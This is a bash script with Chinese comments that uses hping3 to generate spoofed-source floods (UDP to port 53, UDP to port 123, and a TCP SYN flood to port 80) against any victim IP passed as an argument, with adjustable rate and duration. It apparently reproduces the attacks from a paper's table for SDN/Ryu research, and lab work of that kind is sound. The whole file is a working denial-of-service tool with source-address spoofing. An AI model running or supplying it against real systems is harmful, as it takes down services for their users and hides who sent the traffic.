#!/usr/bin/env bash
# attacks.sh — 用 hping3 產生論文 Table 3 的三種攻擊（來源 IP 隨機偽造）
# 用法：attacks.sh <dns|ntp|syn> <victim_ip> [每封包間隔微秒，預設 1000 = 約 1000 pps] [秒數]
# 【注意】未在本機測試。速率過高時 Ryu 會因 packet-in 太多而卡住（這本身就是攻擊效果），請由低速開始調。
KIND=$1; VICTIM=$2; GAP=${3:-1000}; DUR=${4:-300}

case "$KIND" in
  # DNS 放大（到達受害者的封包）：UDP、目的埠 53、封包約 60 bytes（20 IP + 8 UDP + 32 資料）
  dns) CMD="hping3 --udp -p 53 -d 32 --rand-source -i u$GAP $VICTIM" ;;
  # NTP：UDP、目的埠 123、封包約 90 bytes（20 + 8 + 62）
  ntp) CMD="hping3 --udp -p 123 -d 62 --rand-source -i u$GAP $VICTIM" ;;
  # TCP-SYN 洪水：SYN 旗標
  syn) CMD="hping3 -S -p 80 --rand-source -i u$GAP $VICTIM" ;;
  *) echo "kind must be dns|ntp|syn"; exit 1 ;;
esac

echo "[$(date +%s)] start $KIND -> $VICTIM ($CMD)" | tee -a attack_log.txt
timeout "$DUR" $CMD > /dev/null 2>&1
echo "[$(date +%s)] stop  $KIND" | tee -a attack_log.txt
